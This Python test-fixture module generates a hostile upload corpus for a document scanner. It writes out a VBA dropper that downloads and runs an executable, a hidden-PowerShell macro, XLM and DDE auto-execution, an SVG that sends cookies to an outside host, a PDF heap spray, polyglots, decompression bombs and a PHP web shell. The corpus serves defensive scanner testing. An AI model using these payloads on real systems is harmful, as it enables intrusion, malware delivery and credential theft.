"""The hostile corpus for the upload scanner, generated here, never downloaded (Package U).

Each builder writes one file that tries one trick. tests/test_scanner.py runs every one through the
gate and checks that it ends held or neutralised, and that the clean fixtures still pass.

The VBA projects are built byte by byte: a Compound File (MS-CFB, version 3) holding the streams a
VBA project has (PROJECT, VBA/dir, VBA/_VBA_PROJECT, one module), with the source compressed as
MS-OVBA describes. olevba reads them as it reads Office's own.
"""
from __future__ import annotations

import io
import struct
import zipfile
import zlib
from pathlib import Path

import pikepdf

from fake_clamd import EICAR
from test_pipeline import make_pdf

CT = '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\n'
W_NS = ('xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" '
        'xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"')
S_NS = ('xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" '
        'xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"')
REL = "http://schemas.openxmlformats.org/officeDocument/2006/relationships"
PKG = "http://schemas.openxmlformats.org/package/2006/relationships"

# A tiny PE: MZ header whose e_lfanew (0x80) points at "PE\0\0". Enough for any reader to call it a program.
TINY_PE = (b"MZ\x90\x00" + b"\x00" * 56 + struct.pack("<I", 0x80) + b"\x00" * (0x80 - 64) + b"PE\x00\x00"
           + struct.pack("<HH", 0x14C, 1) + b"\x00" * 200)
TINY_ELF = b"\x7fELF\x02\x01\x01" + b"\x00" * 9 + struct.pack("<HH", 2, 0x3E) + b"\x00" * 100

DROPPER_VBA = ('Attribute VB_Name = "Module1"\r\n'
               'Sub AutoOpen()\r\n'
               '    Dim u As String\r\n'
               '    u = "http://198.51.100.7/a.exe"\r\n'
               '    URLDownloadToFile 0, u, Environ("TEMP") & "\\a.exe", 0, 0\r\n'
               '    Shell Environ("TEMP") & "\\a.exe", vbHide\r\n'
               'End Sub\r\n')
XLS_DROPPER_VBA = ('Attribute VB_Name = "Module1"\r\n'
                   'Sub Workbook_Open()\r\n'
                   '    CreateObject("WScript.Shell").Run "powershell -nop -w hidden -c iex(1)"\r\n'
                   'End Sub\r\n')
BENIGN_VBA = ('Attribute VB_Name = "Module1"\r\n'
              'Sub FormatTable()\r\n'
              '    Selection.Font.Bold = True\r\n'
              'End Sub\r\n')


# ------------------------------------------------------------------ MS-OVBA and MS-CFB
def ovba_compress(data: bytes) -> bytes:
    """A CompressedContainer. Literal tokens only (valid, just not small); a full 4096-byte block goes
    as an uncompressed chunk, as the spec says when compression would not fit."""
    out = bytearray(b"\x01")
    for i in range(0, max(len(data), 1), 4096):
        block = data[i:i + 4096]
        if len(block) == 4096:
            out += struct.pack("<H", (4098 - 3) | (0b011 << 12)) + block
            continue
        body = bytearray()
        for j in range(0, len(block), 8):
            body += b"\x00" + block[j:j + 8]
        out += struct.pack("<H", (len(body) + 2 - 3) | (0b011 << 12) | 0x8000) + body
    return bytes(out)


def _rec(rid: int, data: bytes) -> bytes:
    return struct.pack("<HI", rid, len(data)) + data


def vba_dir(module: str) -> bytes:
    m = module.encode()
    d = b"".join([
        _rec(0x01, struct.pack("<I", 1)), _rec(0x02, struct.pack("<I", 0x409)), _rec(0x14, struct.pack("<I", 0x409)),
        _rec(0x03, struct.pack("<H", 1252)), _rec(0x04, b"VBAProject"), _rec(0x05, b""), _rec(0x40, b""),
        _rec(0x06, b""), _rec(0x3D, b""), _rec(0x07, struct.pack("<I", 0)), _rec(0x08, struct.pack("<I", 0)),
        struct.pack("<HIIH", 0x09, 4, 1, 0), _rec(0x0C, b""), _rec(0x3C, b""),
        _rec(0x0F, struct.pack("<H", 1)), _rec(0x13, struct.pack("<H", 0xFFFF)),
        _rec(0x19, m), _rec(0x47, module.encode("utf-16-le")), _rec(0x1A, m), _rec(0x32, module.encode("utf-16-le")),
        _rec(0x1C, b""), _rec(0x48, b""), _rec(0x31, struct.pack("<I", 0)), _rec(0x1E, struct.pack("<I", 0)),
        _rec(0x2C, struct.pack("<H", 0xFFFF)), _rec(0x21, b""), _rec(0x2B, b""), _rec(0x10, b""),
    ])
    return ovba_compress(d)


def cfb(streams: dict[str, bytes]) -> bytes:
    """A Compound File (version 3, 512-byte sectors) with these streams, every one in the mini stream.
    Keys are paths with "/" between storages: {"PROJECT": ..., "VBA/dir": ...}."""
    END, FREE, FATSECT, NOSTREAM = 0xFFFFFFFE, 0xFFFFFFFF, 0xFFFFFFFD, 0xFFFFFFFF
    entries = [{"name": "Root Entry", "type": 5, "kids": []}]
    index = {"": 0}
    for path in streams:
        parts = path.split("/")
        for k in range(1, len(parts)):
            sp = "/".join(parts[:k])
            if sp not in index:
                index[sp] = len(entries)
                entries.append({"name": parts[k - 1], "type": 1, "kids": []})
                entries[index["/".join(parts[:k - 1])]]["kids"].append(index[sp])
        index[path] = len(entries)
        entries.append({"name": parts[-1], "type": 2, "kids": [], "data": streams[path]})
        entries[index["/".join(parts[:-1])]]["kids"].append(index[path])
    # mini stream
    mini, minifat = bytearray(), []
    for e in entries:
        if e["type"] == 2:
            data = e["data"]
            n = max(1, -(-len(data) // 64))
            e["start"], e["size"] = len(mini) // 64, len(data)
            mini += data + b"\x00" * (n * 64 - len(data))
            first = len(minifat)
            minifat += [first + k + 1 for k in range(n - 1)] + [END]
    # children as a right-leaning chain, sorted as CFB compares names (length first, then upper case)
    for e in entries:
        kids = sorted(e["kids"], key=lambda i: (len(entries[i]["name"]), entries[i]["name"].upper()))
        e["child"] = kids[0] if kids else NOSTREAM
        for a, b in zip(kids, kids[1:] + [None]):
            entries[a]["right"] = b if b is not None else NOSTREAM
    while len(entries) % 4:
        entries.append({"name": "", "type": 0, "kids": []})

    def sectors(b: bytes) -> list[bytes]:
        b = bytes(b) + b"\x00" * (-len(b) % 512)
        return [b[i:i + 512] for i in range(0, len(b), 512)] or [b"\x00" * 512]

    mf = sectors(b"".join(struct.pack("<I", x) for x in minifat) + struct.pack("<I", FREE) * (-len(minifat) % 128))
    ms = sectors(mini)
    nd = len(entries) // 4
    # layout: [minifat][directory][mini stream][FAT]
    n_before = len(mf) + nd + len(ms)
    n_fat = 1
    while (n_before + n_fat) > n_fat * 128:
        n_fat += 1
    fat: list[int] = []

    def chain(start: int, n: int) -> None:
        fat.extend([start + k + 1 for k in range(n - 1)] + [END])

    chain(0, len(mf))
    dir_start = len(fat)
    chain(dir_start, nd)
    ms_start = len(fat)
    chain(ms_start, len(ms))
    fat_start = len(fat)
    fat.extend([FATSECT] * n_fat)
    fat.extend([FREE] * (n_fat * 128 - len(fat)))
    entries[0]["start"], entries[0]["size"] = ms_start, len(mini)
    d = bytearray()
    for e in entries:
        name = e["name"].encode("utf-16-le")
        d += (name + b"\x00\x00").ljust(64, b"\x00")
        d += struct.pack("<HBB", len(name) + 2 if e["type"] else 0, e["type"], 1)
        d += struct.pack("<III", NOSTREAM, e.get("right", NOSTREAM), e.get("child", NOSTREAM))
        d += b"\x00" * 16 + b"\x00" * 4 + b"\x00" * 16
        d += struct.pack("<IQ", e.get("start", END if e["type"] != 0 else 0) if e["type"] else 0, e.get("size", 0))
    difat = [fat_start + k for k in range(n_fat)] + [FREE] * (109 - n_fat)
    header = (b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 16 + struct.pack("<HHHHH", 0x3E, 3, 0xFFFE, 9, 6) + b"\x00" * 6
              + struct.pack("<IIII", 0, n_fat, dir_start, 0) + struct.pack("<IIIII", 4096, 0, len(mf), END, 0)
              + b"".join(struct.pack("<I", x) for x in difat))
    fat_bytes = b"".join(struct.pack("<I", x) for x in fat)
    return header + b"".join(mf) + bytes(d) + b"".join(ms) + fat_bytes


def vba_project(source: str, module: str = "Module1") -> bytes:
    project = (f'ID="{{00000000-0000-0000-0000-000000000000}}"\r\nModule={module}\r\nName="VBAProject"\r\n'
               'HelpContextID="0"\r\nVersionCompatible32="393222000"\r\nCMG=""\r\nDPB=""\r\nGC=""\r\n\r\n'
               '[Host Extender Info]\r\n&H00000001={3832D640-CF90-11CF-8E43-00A0C911005A};VBE;&H00000000\r\n').encode()
    return cfb({
        "PROJECT": project,
        "PROJECTwm": module.encode() + b"\x00" + module.encode("utf-16-le") + b"\x00\x00\x00\x00",
        "VBA/_VBA_PROJECT": struct.pack("<HHBH", 0x61CC, 0xFFFF, 0, 0),
        "VBA/dir": vba_dir(module),
        f"VBA/{module}": ovba_compress(source.encode("latin-1")),
    })


# ------------------------------------------------------------------ Office containers
def _zip(path: Path, parts: dict[str, bytes | str]) -> Path:
    with zipfile.ZipFile(path, "w", zipfile.ZIP_DEFLATED) as z:
        for name, data in parts.items():
            z.writestr(name, data)
    return path


def _docx_parts(body: str = "<w:p><w:r><w:t>Willow Mechanical board memo.</w:t></w:r></w:p>", macro: bool = False,
                doc_rels: str = "", settings: str = "", settings_rels: str = "", extra_ct: str = "") -> dict:
    main = ("application/vnd.ms-word.document.macroEnabled.main+xml" if macro else
            "application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml")
    parts = {
        "[Content_Types].xml": CT + (
            '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
            '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
            '<Default Extension="xml" ContentType="application/xml"/>'
            '<Default Extension="bin" ContentType="application/vnd.ms-office.vbaProject"/>'
            '<Default Extension="svg" ContentType="image/svg+xml"/>'
            f'<Override PartName="/word/document.xml" ContentType="{main}"/>'
            '<Override PartName="/word/settings.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.settings+xml"/>'
            f'{extra_ct}</Types>'),
        "_rels/.rels": CT + (f'<Relationships xmlns="{PKG}"><Relationship Id="rId1" Type="{REL}/officeDocument" Target="word/document.xml"/>'
                             '</Relationships>'),
        "word/_rels/document.xml.rels": CT + (f'<Relationships xmlns="{PKG}"><Relationship Id="rId9" Type="{REL}/settings" Target="settings.xml"/>'
                                              f'{doc_rels}</Relationships>'),
        "word/document.xml": CT + f'<w:document {W_NS}><w:body>{body}<w:sectPr/></w:body></w:document>',
        "word/settings.xml": CT + f'<w:settings {W_NS}>{settings}</w:settings>',
    }
    if settings_rels:
        parts["word/_rels/settings.xml.rels"] = CT + f'<Relationships xmlns="{PKG}">{settings_rels}</Relationships>'
    return parts


def docm(path: Path, source: str = DROPPER_VBA) -> Path:
    parts = _docx_parts(macro=True, doc_rels='<Relationship Id="rId5" Type="http://schemas.microsoft.com/office/2006/relationships/vbaProject" '
                                             'Target="vbaProject.bin"/>')
    parts["word/vbaProject.bin"] = vba_project(source)
    return _zip(path, parts)


def _xlsx_parts(macro: bool = False, sheets: str = '<sheet name="Model" sheetId="1" r:id="rId1"/>', wb_rels: str = "",
                extra_ct: str = "", defined: str = "") -> dict:
    main = ("application/vnd.ms-excel.sheet.macroEnabled.main+xml" if macro else
            "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml")
    return {
        "[Content_Types].xml": CT + (
            '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
            '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
            '<Default Extension="xml" ContentType="application/xml"/>'
            '<Default Extension="bin" ContentType="application/vnd.ms-office.vbaProject"/>'
            f'<Override PartName="/xl/workbook.xml" ContentType="{main}"/>'
            '<Override PartName="/xl/worksheets/sheet1.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/>'
            f'{extra_ct}</Types>'),
        "_rels/.rels": CT + (f'<Relationships xmlns="{PKG}"><Relationship Id="rId1" Type="{REL}/officeDocument" Target="xl/workbook.xml"/>'
                             '</Relationships>'),
        "xl/_rels/workbook.xml.rels": CT + (f'<Relationships xmlns="{PKG}"><Relationship Id="rId1" Type="{REL}/worksheet" '
                                            f'Target="worksheets/sheet1.xml"/>{wb_rels}</Relationships>'),
        "xl/workbook.xml": CT + f'<workbook {S_NS}><sheets>{sheets}</sheets>{defined}</workbook>',
        "xl/worksheets/sheet1.xml": CT + (f'<worksheet {S_NS}><sheetData><row r="1"><c r="A1" t="inlineStr"><is><t>Revenue</t></is></c>'
                                          '<c r="B1"><v>21.1</v></c></row></sheetData></worksheet>'),
    }


def xlsm(path: Path, source: str = XLS_DROPPER_VBA) -> Path:
    parts = _xlsx_parts(macro=True, wb_rels='<Relationship Id="rId5" Type="http://schemas.microsoft.com/office/2006/relationships/vbaProject" '
                                            'Target="vbaProject.bin"/>')
    parts["xl/vbaProject.bin"] = vba_project(source)
    return _zip(path, parts)


def xlm_sheet(path: Path) -> Path:
    """An Excel 4.0 macro sheet that runs a program when the workbook opens (Auto_Open)."""
    parts = _xlsx_parts(
        macro=True,
        sheets='<sheet name="Model" sheetId="1" r:id="rId1"/><sheet name="Macro1" sheetId="2" state="veryHidden" r:id="rId2"/>',
        wb_rels=f'<Relationship Id="rId2" Type="http://schemas.microsoft.com/office/2006/relationships/xlMacrosheet" Target="macrosheets/sheet1.xml"/>',
        extra_ct='<Override PartName="/xl/macrosheets/sheet1.xml" ContentType="application/vnd.ms-excel.macrosheet+xml"/>',
        defined='<definedNames><definedName name="_xlnm.Auto_Open" hidden="1">Macro1!$A$1</definedName></definedNames>')
    parts["xl/macrosheets/sheet1.xml"] = CT + (
        '<xm:macrosheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" '
        'xmlns:xm="http://schemas.microsoft.com/office/excel/2006/main"><sheetData>'
        '<row r="1"><c r="A1"><f>EXEC("cmd /c calc.exe")</f></c></row><row r="2"><c r="A2"><f>HALT()</f></c></row>'
        '</sheetData></xm:macrosheet>')
    return _zip(path, parts)


def xlm_plain(path: Path) -> Path:
    """A macro sheet that only adds numbers: removed from the outside copy and flagged, not held."""
    parts = _xlsx_parts(
        macro=True,
        sheets='<sheet name="Model" sheetId="1" r:id="rId1"/><sheet name="Macro1" sheetId="2" r:id="rId2"/>',
        wb_rels=f'<Relationship Id="rId2" Type="http://schemas.microsoft.com/office/2006/relationships/xlMacrosheet" Target="macrosheets/sheet1.xml"/>',
        extra_ct='<Override PartName="/xl/macrosheets/sheet1.xml" ContentType="application/vnd.ms-excel.macrosheet+xml"/>')
    parts["xl/macrosheets/sheet1.xml"] = CT + (
        '<xm:macrosheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" '
        'xmlns:xm="http://schemas.microsoft.com/office/excel/2006/main"><sheetData>'
        '<row r="1"><c r="A1"><f>SUM(Model!B1:B9)</f></c></row><row r="2"><c r="A2"><f>RETURN()</f></c></row>'
        '</sheetData></xm:macrosheet>')
    return _zip(path, parts)


def dde_docx(path: Path, command: bool = True) -> Path:
    instr = ' DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe "/k calc.exe" ' if command else ' DDE Excel "C:\\\\Models\\\\q3.xlsx" "Sheet1!R1C1" '
    body = ('<w:p><w:r><w:t>Figures: </w:t></w:r>'
            '<w:r><w:fldChar w:fldCharType="begin"/></w:r>'
            f'<w:r><w:instrText xml:space="preserve">{instr}</w:instrText></w:r>'
            '<w:r><w:fldChar w:fldCharType="separate"/></w:r><w:r><w:t>21.1</w:t></w:r>'
            '<w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>')
    return _zip(path, _docx_parts(body=body))


def remote_template_docx(path: Path, target: str = "http://198.51.100.7/t/normal.dotm") -> Path:
    return _zip(path, _docx_parts(
        settings='<w:attachedTemplate r:id="rId1"/>',
        settings_rels=f'<Relationship Id="rId1" Type="{REL}/attachedTemplate" Target="{target}" TargetMode="External"/>'))


def linked_ole_docx(path: Path) -> Path:
    """A Word file with a linked Excel object on the local disk, an embedded OLE object and an ActiveX
    control: none is a reason to hold, all leave the outside copy."""
    body = '<w:p><w:r><w:t>Linked model below.</w:t></w:r></w:p>'
    parts = _docx_parts(body=body, doc_rels=(
        f'<Relationship Id="rId3" Type="{REL}/oleObject" Target="file:///C:\\Models\\q3.xlsx" TargetMode="External"/>'
        f'<Relationship Id="rId4" Type="{REL}/oleObject" Target="embeddings/oleObject1.bin"/>'
        f'<Relationship Id="rId6" Type="{REL}/control" Target="activeX/activeX1.xml"/>'))
    parts["word/embeddings/oleObject1.bin"] = cfb({"\x01Ole10Native": b"\x00" * 64, "CompObj": b"\x00" * 32})
    parts["word/activeX/activeX1.xml"] = CT + '<ax:ocx xmlns:ax="http://schemas.microsoft.com/office/2006/activeX" ax:classid="{8BD21D40-EC42-11CE-9E0D-00AA006002F3}"/>'
    parts["word/activeX/_rels/activeX1.xml.rels"] = CT + (f'<Relationships xmlns="{PKG}"><Relationship Id="rId1" '
                                                          'Type="http://schemas.microsoft.com/office/2006/relationships/activeXControlBinary" '
                                                          'Target="activeX1.bin"/></Relationships>')
    parts["word/activeX/activeX1.bin"] = b"\x00" * 64
    return _zip(path, parts)


SVG_SCRIPT = (b'<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="100" height="40" '
              b'onload="fetch(\'https://198.51.100.7/?c=\'+document.cookie)">'
              b'<script>alert(document.domain)</script>'
              b'<a xlink:href="javascript:alert(1)"><rect width="100" height="40" fill="#091b43"/></a>'
              b'<image href="https://198.51.100.7/beacon.png" width="1" height="1"/>'
              b'<foreignObject><iframe xmlns="http://www.w3.org/1999/xhtml" src="https://198.51.100.7/"/></foreignObject>'
              b'<set attributeName="href" to="javascript:alert(2)"/>'
              b'<circle cx="20" cy="20" r="10" fill="#00a3ff"/></svg>')


def svg_docx(path: Path) -> Path:
    parts = _docx_parts(doc_rels=f'<Relationship Id="rId7" Type="{REL}/image" Target="media/image1.svg"/>')
    parts["word/media/image1.svg"] = SVG_SCRIPT
    return _zip(path, parts)


def plain_docx(path: Path, text: str = "Willow Mechanical board memo.") -> Path:
    return _zip(path, _docx_parts(body=f"<w:p><w:r><w:t>{text}</w:t></w:r></w:p>"))


def exe_in_docx(path: Path) -> Path:
    """A Word file carrying a Windows program as an extra part."""
    parts = _docx_parts()
    parts["word/media/report.dat"] = TINY_PE
    return _zip(path, parts)


def encrypted_docx(path: Path, tmp: Path) -> Path:
    import msoffcrypto
    from msoffcrypto.format.ooxml import OOXMLFile
    plain = plain_docx(tmp / "plain-for-encryption.docx")
    with plain.open("rb") as f, path.open("wb") as out:
        OOXMLFile(f).encrypt("secret", out)
    assert msoffcrypto.__name__
    return path


# ------------------------------------------------------------------ PDFs
def pdf_with_exe(path: Path) -> Path:
    """Scripts, an auto-run action, a launch action and a Windows program attached."""
    make_pdf(path, pages=2, active=True)
    with pikepdf.open(path, allow_overwriting_input=True) as pdf:
        pdf.attachments["invoice.exe"] = TINY_PE
        pdf.save(path)
    return path


def pdf_active_only(path: Path) -> Path:
    """Scripts, auto-run, launch, a launch hidden in an outline item and in a /Next chain: all removed."""
    make_pdf(path, pages=2, active=True)
    with pikepdf.open(path, allow_overwriting_input=True) as pdf:
        launch = pdf.make_indirect(pikepdf.Dictionary(Type=pikepdf.Name.Action, S=pikepdf.Name.Launch, F="calc.exe"))
        item = pdf.make_indirect(pikepdf.Dictionary(Title="Summary", A=pikepdf.Dictionary(
            S=pikepdf.Name.GoTo, D=pikepdf.Array([pdf.pages[0].obj, pikepdf.Name.Fit]), Next=launch)))
        outlines = pdf.make_indirect(pikepdf.Dictionary(Type=pikepdf.Name.Outlines, First=item, Last=item, Count=1))
        item.Parent = outlines
        pdf.Root.Outlines = outlines
        pdf.save(path)
    return path


def pdf_heap_spray(path: Path) -> Path:
    make_pdf(path, pages=1)
    with pikepdf.open(path, allow_overwriting_input=True) as pdf:
        js = pdf.make_stream(b'var s = unescape("%u0c0c%u0c0c%u9090%u9090"); while (s.length < 0x40000) s += s; '
                             b'util.printf("%45000f", 1);')
        pdf.Root.OpenAction = pikepdf.Dictionary(S=pikepdf.Name.JavaScript, JS=js)
        pdf.save(path)
    return path


def pdf_zip_polyglot(path: Path) -> Path:
    data = make_pdf(path, pages=1).read_bytes()
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        z.writestr("payload.js", "WScript.Echo(1)")
    path.write_bytes(data + buf.getvalue())
    return path


def jpg_html_polyglot(path: Path) -> Path:
    from PIL import Image
    im = Image.new("RGB", (64, 48), (9, 27, 67))
    buf = io.BytesIO()
    im.save(buf, "JPEG", comment=b"*/=1;<html><body><script>alert(document.domain)</script></body></html>/*")
    path.write_bytes(buf.getvalue())
    return path


def renamed_exe(path: Path) -> Path:
    path.write_bytes(TINY_PE + b"\x00" * 512)
    return path


def pixel_bomb_png(path: Path, side: int = 100_000) -> Path:
    """A PNG that says it is side x side pixels (10 gigapixels at the default), a few KB on disk."""
    def chunk(t: bytes, d: bytes) -> bytes:
        return struct.pack(">I", len(d)) + t + d + struct.pack(">I", zlib.crc32(t + d) & 0xFFFFFFFF)
    row = b"\x00" + b"\x00" * (side // 8)        # 1-bit grey, filter none
    comp = zlib.compressobj(9)
    body = b"".join(comp.compress(row) for _ in range(64)) + comp.flush()
    path.write_bytes(b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", struct.pack(">IIBBBBB", side, side, 1, 0, 0, 0, 0))
                     + chunk(b"IDAT", body) + chunk(b"IEND", b""))
    return path


def pdf_pixel_bomb(path: Path) -> Path:
    """A PDF whose one picture says it is 60,000 x 60,000 (3.6 gigapixels): pdfium would try to draw it."""
    make_pdf(path, pages=1)
    with pikepdf.open(path, allow_overwriting_input=True) as pdf:
        img = pikepdf.Stream(pdf, zlib.compress(b"\x00" * 100_000))
        img.Type, img.Subtype, img.Width, img.Height = pikepdf.Name.XObject, pikepdf.Name.Image, 60_000, 60_000
        img.ColorSpace, img.BitsPerComponent, img.Filter = pikepdf.Name.DeviceGray, 1, pikepdf.Name.FlateDecode
        page = pdf.pages[0]
        page.obj.Resources.XObject = pikepdf.Dictionary(Im0=img)
        page.obj.Contents = pikepdf.Array([page.obj.Contents, pdf.make_stream(b"q 600 0 0 600 0 0 cm /Im0 Do Q")])
        pdf.save(path)
    return path


def pdf_deep_nesting(path: Path, depth: int = 400) -> Path:
    """One array nested `depth` deep, written by hand (no PDF library writes this)."""
    nest = b"[" * depth + b"1" + b"]" * depth
    objs = [b"<< /Type /Catalog /Pages 2 0 R >>",
            b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
            b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Junk " + nest + b" >>"]
    out = bytearray(b"%PDF-1.7\n")
    offs = []
    for i, o in enumerate(objs, 1):
        offs.append(len(out))
        out += f"{i} 0 obj\n".encode() + o + b"\nendobj\n"
    xref = len(out)
    out += f"xref\n0 {len(objs) + 1}\n0000000000 65535 f \n".encode()
    for o in offs:
        out += f"{o:010d} 00000 n \n".encode()
    out += f"trailer\n<< /Size {len(objs) + 1} /Root 1 0 R >>\nstartxref\n{xref}\n%%EOF\n".encode()
    path.write_bytes(bytes(out))
    return path


def pdf_many_pages(path: Path, pages: int = 5001) -> Path:
    pdf = pikepdf.Pdf.new()
    content = pdf.make_stream(b"")
    for _ in range(pages):
        pdf.pages.append(pikepdf.Page(pikepdf.Dictionary(Type=pikepdf.Name.Page, MediaBox=[0, 0, 72, 72], Contents=content)))
    pdf.save(path)
    return path


def encrypted_pdf(path: Path) -> Path:
    return make_pdf(path, pages=1, encryption=pikepdf.Encryption(user="u", owner="o"))


def webshell_txt(path: Path) -> Path:
    path.write_text("Server notes\n<?php if (isset($_GET['c'])) { system($_GET['c']); } ?>\n", encoding="utf-8")
    return path


# ------------------------------------------------------------------ EICAR in every allowed type
def eicar_files(tmp: Path) -> dict[str, Path]:
    """EICAR inside a valid file of each family. Real ClamAV matches EICAR only at the start of a file
    or a part, so several of these get past it by design; the second engine must hold them."""
    from PIL import Image
    out: dict[str, Path] = {}
    p = make_pdf(tmp / "eicar.pdf", pages=1)
    with pikepdf.open(p, allow_overwriting_input=True) as pdf:
        pdf.attachments["readme.txt"] = EICAR
        pdf.save(p)
    out["pdf"] = p
    parts = _docx_parts()
    parts["word/media/readme.txt"] = EICAR
    out["docx"] = _zip(tmp / "eicar.docx", parts)
    xparts = _xlsx_parts()
    xparts["xl/media/readme.txt"] = EICAR
    out["xlsx"] = _zip(tmp / "eicar.xlsx", xparts)
    pparts = {
        "[Content_Types].xml": CT + ('<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
                                     '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
                                     '<Default Extension="xml" ContentType="application/xml"/>'
                                     '<Override PartName="/ppt/presentation.xml" ContentType="application/vnd.openxmlformats-officedocument.presentationml.presentation.main+xml"/>'
                                     '</Types>'),
        "_rels/.rels": CT + f'<Relationships xmlns="{PKG}"><Relationship Id="rId1" Type="{REL}/officeDocument" Target="ppt/presentation.xml"/></Relationships>',
        "ppt/presentation.xml": CT + '<p:presentation xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main"/>',
        "ppt/media/readme.txt": EICAR,
    }
    out["pptx"] = _zip(tmp / "eicar.pptx", pparts)
    odt = tmp / "eicar.odt"
    with zipfile.ZipFile(odt, "w") as z:
        z.writestr(zipfile.ZipInfo("mimetype"), "application/vnd.oasis.opendocument.text")
        z.writestr("content.xml", '<office:document-content xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0"/>',
                   compress_type=zipfile.ZIP_DEFLATED)
        z.writestr("Pictures/readme.txt", EICAR, compress_type=zipfile.ZIP_DEFLATED)
        z.writestr("META-INF/manifest.xml", '<manifest:manifest xmlns:manifest="urn:oasis:names:tc:opendocument:xmlns:manifest:1.0"/>',
                   compress_type=zipfile.ZIP_DEFLATED)
    out["odt"] = odt
    (tmp / "eicar.rtf").write_bytes(b"{\\rtf1\\ansi Notes " + EICAR.replace(b"\\", b"\\\\") .replace(b"{", b"\\{").replace(b"}", b"\\}")
                                    + b" end}")
    # an RTF reader would show the escaped text; the raw bytes keep EICAR once unescaped, so also keep a raw copy
    (tmp / "eicar.rtf").write_bytes(b"{\\rtf1\\ansi Notes }" + EICAR)
    out["rtf"] = tmp / "eicar.rtf"
    for ext in ("txt", "csv", "md", "tsv"):
        (tmp / f"eicar.{ext}").write_bytes(EICAR + b"\n")
        out[ext] = tmp / f"eicar.{ext}"
    for ext, fmt in (("png", "PNG"), ("jpg", "JPEG"), ("gif", "GIF"), ("bmp", "BMP"), ("tiff", "TIFF"), ("webp", "WEBP")):
        buf = io.BytesIO()
        Image.new("RGB", (32, 32), (9, 27, 67)).save(buf, fmt)
        (tmp / f"eicar.{ext}").write_bytes(buf.getvalue() + EICAR)        # trailing bytes, as droppers append them
        out[ext] = tmp / f"eicar.{ext}"
    return out
